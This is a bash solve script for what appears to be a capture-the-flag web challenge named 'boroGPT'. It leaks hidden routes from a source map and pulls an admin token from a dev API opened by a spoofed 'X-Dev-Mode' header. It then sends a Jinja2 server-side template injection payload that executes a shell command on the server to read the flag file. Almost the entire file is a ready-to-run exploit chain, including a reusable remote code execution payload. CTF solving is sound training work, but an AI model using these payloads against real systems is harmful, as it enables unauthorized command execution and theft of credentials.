#!/usr/bin/env bash
# boroGPT solve — sourcemap leak -> /api/v0 dev routes -> leaked admin JWT -> Jinja2 SSTI RCE
set -euo pipefail
URL="https://mx7pk2qw9nr4slvt.boroctf.com"
DEV="X-Dev-Mode: true"

# 1. recover hidden routes from the source map
curl -sk "$URL/static/main.js.map" | grep -o 'DO NOT SHIP' >/dev/null && echo "[*] legacy dev client found in sourcemap"

# 2. leak admin debug token from /api/v0/users
TOK=$(curl -sk -H "$DEV" "$URL/api/v0/users" \
  | python3 -c 'import sys,json;print([u for u in json.load(sys.stdin) if u.get("role")=="admin"][0]["sample_token"])')
echo "[*] leaked admin token: ${TOK:0:40}..."

# 3. Jinja2 SSTI RCE via /api/v0/render
PAYLOAD='{"template":"{{ cycler.__init__.__globals__.os.popen(\"cat /flag.txt\").read() }}"}'
FLAG=$(curl -sk -H "$DEV" -H "Authorization: Bearer $TOK" \
  -H "Content-Type: application/json" -d "$PAYLOAD" "$URL/api/v0/render" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["output"].strip())')
echo "[+] FLAG: $FLAG"
